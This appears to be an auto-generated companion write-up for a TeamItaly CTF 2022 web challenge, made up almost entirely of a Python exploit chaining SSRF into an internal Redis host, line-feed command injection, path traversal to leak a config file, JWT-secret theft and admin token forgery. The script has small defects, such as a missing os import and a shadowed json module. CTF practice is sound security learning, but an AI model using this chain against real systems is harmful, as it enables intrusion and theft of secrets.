# TeamItaly CTF 2022

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-01D432E4FA8C3E8E`
> Repository: TeamItaly/TeamItalyCTF-2022
> Original path: ScheiChecker/README.md
> Source: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/ScheiChecker/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** TeamItalyCTF 2022
**Difficulty:** 

## Description

The challenge is a webapp which lets you display updated Italian Lira ERC20 Token prices. Source code is available for download, and necessary to solve the challenge. Flag is in the admin control panel.

## Concept

The challenge is a webapp which lets you display updated Italian Lira ERC20 Token prices. Source code is available for download, and necessary to solve the challenge. Flag is in the admin control panel.

## Objective

Reproduce the documented solution for TeamItaly CTF 2022 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploit

## Tools

python, strings, file

## Phases

### exploitation: Exploit

Requires PyJWT, secrets, and requests.

```python
import re
import jwt
import sys
import json
import secrets
import hashlib
import requests

from urllib.parse import quote

# Retrieve flag from the remote service
challenge_url = os.environ.get(
    "URL", "http://schei-checker.challs.teamitaly.eu:15001")
redis_url = 'schei-redis:6379'

# Generate a random IP (doesn't need to be a valid one)
random_ip = secrets.token_hex(12)
random_ip_hash  = hashlib.sha256(random_ip.encode()).hexdigest()
print("[*] Random IP: %s" % random_ip)
print("[*] Random IP hash: %s" % random_ip_hash)

# Create a JSON string with the IP registered as banned,
# and the ban page changed to the server config file
json = '"' + json.dumps({
    "ip": random_ip,
    "banPage": "../config.js",
    "attempts": 40
}).replace('"', '\\"') + '"'

# Use the HTTP Authentication trick to connect to Redis instead of the challenge server,
# and use the query string line feed injection to register the JSON payload into redis
redis_attack = "set auth#%s %s\n" % (random_ip_hash, json)
url_attack = (
    "@" + redis_url + "/?"+
    "\n" +
    redis_attack +
    "\n"
)
url = challenge_url+'/pricesAPI/getPrice?url=' + quote(url_attack)
print("[*] Attack URL: %s" % url_attack)
print("[*] Final URL: %s" % url)
print("[*] Redis attack: %s" % redis_attack)

response = requests.get(url).text
print("[*] Response: %s" % response)

# Make a login request to retrieve the ban page (which is now the config file)
config = requests.post(challenge_url+'/adminAPI/login?', json={
    "username": "admin",
    "password": random_ip_hash[:10]
}, headers={'X-Forwarded-For': random_ip}).text
print("[*] Configuration file:\n    %s" % config.replace("\r\n", "\n").replace("\n", "\n    "))

# Parse the JWT secret from the configuration file
jwt_secret = re.search(r'jwtSecret[ ]*=[ ]*[\`\"\'](.*)[\`\"\']', config)
jwt_secret = jwt_secret.group(1)
print("[*] JWT secret: %s" % jwt_secret)

# Craft admin JWT token
admin_token = jwt.encode({'username': 'admin'}, jwt_secret, algorithm='HS256')
print("[*] Admin JWT token: %s" % admin_token)

# Request the flag from the admin panel
flag = requests.get(challenge_url+'/adminAPI/getCTFFlag', headers={'Authorization': 'Bearer ' + admin_token}).json()
print("[*] Flag: %s" % flag)
```

## Source

- Repository: `TeamItaly/TeamItalyCTF-2022`
- Path: `ScheiChecker/README.md`
- Commit: `56f6d1c2a951132080269782c451692150518d44`
- URL: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/ScheiChecker/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
